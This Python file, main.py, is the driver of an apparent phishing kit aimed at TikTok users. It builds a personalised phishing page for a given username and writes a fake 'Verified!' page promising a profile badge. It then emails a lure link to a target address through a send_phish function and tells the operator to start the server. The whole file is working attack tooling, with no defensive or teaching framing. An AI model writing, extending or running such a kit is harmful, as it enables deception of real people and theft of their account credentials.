# main.py
import sys, os
from config import CONFIG
from page_builder import build_page
from mailer import send_phish

SUCCESS_HTML = (
    "<html><body style='font-family:Arial;text-align:center;margin-top:20vh'>"
    "<h1 style='color:#fe2c55'>✅ Verified!</h1>"
    "<p>Your badge will appear on your profile within 24 hours.</p>"
    "</body></html>"
)

def main(username: str, target_email: str):
    print(f"[*] Building phishing page for @{username} …")
    build_page(username)

    os.makedirs("static/pages", exist_ok=True)
    with open("static/pages/success.html", "w", encoding="utf-8") as f:
        f.write(SUCCESS_HTML)

    url = f"{CONFIG['public_url']}/p/{username}"
    print(f"[*] Sending lure to {target_email} (link = {url})")
    send_phish(target_email, username, url)
    print("[✓] Done. Start the server:  python server.py")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python main.py <tiktok_username> <target_email>")
        sys.exit(1)
    main(sys.argv[1], sys.argv[2])
